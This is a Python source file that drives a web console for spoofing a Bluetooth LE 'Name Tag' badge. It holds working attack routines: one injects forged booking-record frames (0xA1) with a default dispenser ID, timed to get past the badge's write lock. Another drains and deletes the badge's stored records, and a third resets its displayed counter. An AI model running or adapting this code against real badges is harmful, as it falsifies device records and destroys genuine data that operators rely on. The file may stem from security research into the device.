"""
Attack/verify runners + a tiny single-job manager for the Name Tag web console.

All BLE work is serialized by one module-global asyncio.Lock (only one radio op
at a time). Long-running actions run as a single cancellable asyncio.Task and
stream structured events to a broadcast bus that the SSE endpoint drains.

Event shapes (all JSON, all carry `type` and `ts`):
  {type:"log",      ts, msg, level?}          human-readable line
  {type:"progress", ts, label, done, total?, acked?, msg?}
  {type:"done",     ts, kind, msg, ...summary} terminal success
  {type:"error",    ts, msg}                   terminal failure
  {type:"stopped",  ts, msg}                   cancelled by user
"""

import asyncio
import sys
from pathlib import Path

from bleak import BleakClient

# Import the shared protocol lib from the parent spoofer/ directory.
sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
import nametag_lib as nt  # noqa: E402


# ---- broadcast bus -----------------------------------------------------------
class EventBus:
    """Fan-out: each SSE client subscribes its own queue; publish hits them all."""

    def __init__(self) -> None:
        self._subs: set[asyncio.Queue] = set()

    def subscribe(self) -> asyncio.Queue:
        q: asyncio.Queue = asyncio.Queue()
        self._subs.add(q)
        return q

    def unsubscribe(self, q: asyncio.Queue) -> None:
        self._subs.discard(q)

    def publish(self, event: dict) -> None:
        for q in list(self._subs):
            try:
                q.put_nowait(event)
            except asyncio.QueueFull:  # pragma: no cover - unbounded queues
                pass


bus = EventBus()
ble_lock = asyncio.Lock()


def emit(type_: str, **kw) -> None:
    bus.publish({"type": type_, "ts": nt.ts(), **kw})


# ---- single-job manager ------------------------------------------------------
class JobManager:
    def __init__(self) -> None:
        self.task: asyncio.Task | None = None
        self.kind: str | None = None

    @property
    def running(self) -> bool:
        return self.task is not None and not self.task.done()

    def start(self, kind: str, factory) -> bool:
        """Start `factory()` (a zero-arg coroutine fn) as the current job.
        Returns False if a job is already running."""
        if self.running:
            return False
        self.kind = kind
        self.task = asyncio.create_task(self._run(factory))
        return True

    async def _run(self, factory) -> None:
        try:
            await factory()
        except asyncio.CancelledError:
            emit("stopped", msg="Stopped by user; badge disconnected.")
            raise
        except Exception as e:  # surface any unexpected failure to the console
            emit("error", msg=f"{type(e).__name__}: {e}")
        finally:
            self.kind = None

    async def stop(self) -> bool:
        if not self.running:
            return False
        self.task.cancel()
        try:
            await self.task
        except asyncio.CancelledError:
            pass
        return True


jobs = JobManager()


# ---- scan (short, awaited directly by the endpoint) --------------------------
async def scan(scan_s: float = 8.0) -> list[dict]:
    async with ble_lock:
        emit("log", msg=f"Scanning {scan_s:.0f}s for Name Tags…")
        badges = await nt.scan_nametags(scan_s)
        if badges:
            emit("log", msg=f"Found {len(badges)} badge(s): "
                            + ", ".join(b["addr"][:8] for b in badges))
        else:
            emit("log", level="warn", msg="No Name Tags found — move closer / retry.")
        return badges


# ---- attack A: coordinated CMD_WR_BOOKING_RECORD with a gap ------------------
async def run_coordinated(target: str, count: int, gap: float,
                          label: str = "coordinated") -> None:
    """CMD_WR_BOOKING_RECORD (0xA1) writes. label='single' for the one-shot button."""
    async with ble_lock:
        frame = nt.build_booking_frame(nt.DEFAULT_DISPENSER_ID)
        head = "Single write" if label == "single" else "Coordinated"
        emit("log", msg=f"{head}: {count} write(s), gap {gap}s. Frame: {frame.hex(' ')}")
        device = await nt.find_nametag(target, scan_s=15.0)
        if device is None:
            emit("error", msg="Badge not found — run Scan again.")
            return
        emit("log", msg=f"Connecting to {device.address}…")
        acked = 0
        async with BleakClient(device, timeout=15.0) as client:
            emit("log", msg=f"Connected. MTU={client.mtu_size}")
            for i in range(1, count + 1):
                try:
                    await client.write_gatt_char(nt.CHR_WRITE, frame, response=True)
                    acked += 1
                except Exception as e:
                    emit("log", level="warn",
                         msg=f"write #{i} failed: {type(e).__name__}: {e}")
                emit("progress", label=label, done=i, total=count, acked=acked)
                if i < count:
                    await asyncio.sleep(gap)
        if count == 1:
            done_msg = f"{acked}/1 write acknowledged. Use Verify to confirm it landed."
        else:
            done_msg = (f"{acked}/{count} writes acknowledged. Use Verify to count how many "
                        f"actually landed (the ~31 s lock silently drops closely-spaced writes).")
        emit("done", kind=label, acked=acked, total=count, msg=done_msg)


# ---- verify: drain the queue and tally by signature (destructive) ------------
async def run_verify(target: str, max_records: int = nt.MAX_DRAIN) -> None:
    async with ble_lock:
        emit("log", msg=f"Verify: draining up to {max_records} record(s) from {target} "
                        f"(this deletes them).")
        device = await nt.find_nametag(target, scan_s=15.0)
        if device is None:
            emit("error", msg="Badge not found — run Scan again.")
            return
        emit("log", msg=f"Connecting to {device.address}…")
        tally: dict[str, int] = {}
        examples: dict[str, str] = {}
        drained = 0
        async with BleakClient(device, timeout=15.0) as client:
            emit("log", msg="Connected. CMD_RD_BOOKING → reading queue head.")
            await client.write_gatt_char(nt.CHR_WRITE, bytes([nt.CMD_RD_BOOKING]), response=True)
            await asyncio.sleep(0.15)
            for i in range(1, max_records + 1):
                try:
                    buf = bytes(await client.read_gatt_char(nt.CHR_READ))
                except Exception as e:
                    emit("log", level="warn", msg=f"read failed: {type(e).__name__}: {e}")
                    break
                cat = nt.category(buf)
                if cat == "empty":
                    emit("log", msg=f"#{i}: queue empty.")
                    break
                # The web tool only injects 0xA1 ("deadbeef"); it has no set_user mode,
                # so any sparse marker is just pre-existing data — report it as "other".
                if cat == "set_user":
                    cat = "other"
                tally[cat] = tally.get(cat, 0) + 1
                examples.setdefault(cat, buf.hex(" "))
                drained += 1
                emit("progress", label="verify", done=drained, total=None,
                     msg=f"#{i}: {cat}")
                try:
                    await client.write_gatt_char(nt.CHR_WRITE, bytes([nt.CMD_DEL_BOOKING]),
                                                 response=True)
                    await asyncio.sleep(0.12)
                except Exception as e:
                    emit("log", level="warn", msg=f"del failed: {type(e).__name__}: {e}")
                    break
        emit("done", kind="verify", tally=tally, examples=examples, drained=drained,
             msg=f"Drained {drained} record(s); queue now empty.")


# ---- reset counter: CMD_RESET_COUNTERS (0xB2 be ef) — clears the on-screen count ----
async def run_reset_counters(target: str) -> None:
    async with ble_lock:
        emit("log", msg=f"Reset counter: CMD_RESET_COUNTERS "
                        f"({nt.RESET_COUNTERS_FRAME.hex(' ')}) on {target}.")
        device = await nt.find_nametag(target, scan_s=15.0)
        if device is None:
            emit("error", msg="Badge not found — run Scan again.")
            return
        emit("log", msg=f"Connecting to {device.address}…")
        async with BleakClient(device, timeout=15.0) as client:
            emit("log", msg=f"Connected. MTU={client.mtu_size}")
            await client.write_gatt_char(nt.CHR_WRITE, nt.RESET_COUNTERS_FRAME, response=True)
        # The counter is display-only and not BLE-readable, so we cannot confirm in-band.
        emit("done", kind="reset",
             msg="Counter reset acknowledged — the badge's on-screen count should now read 0 "
                 "(confirm visually). The record queue is untouched.")
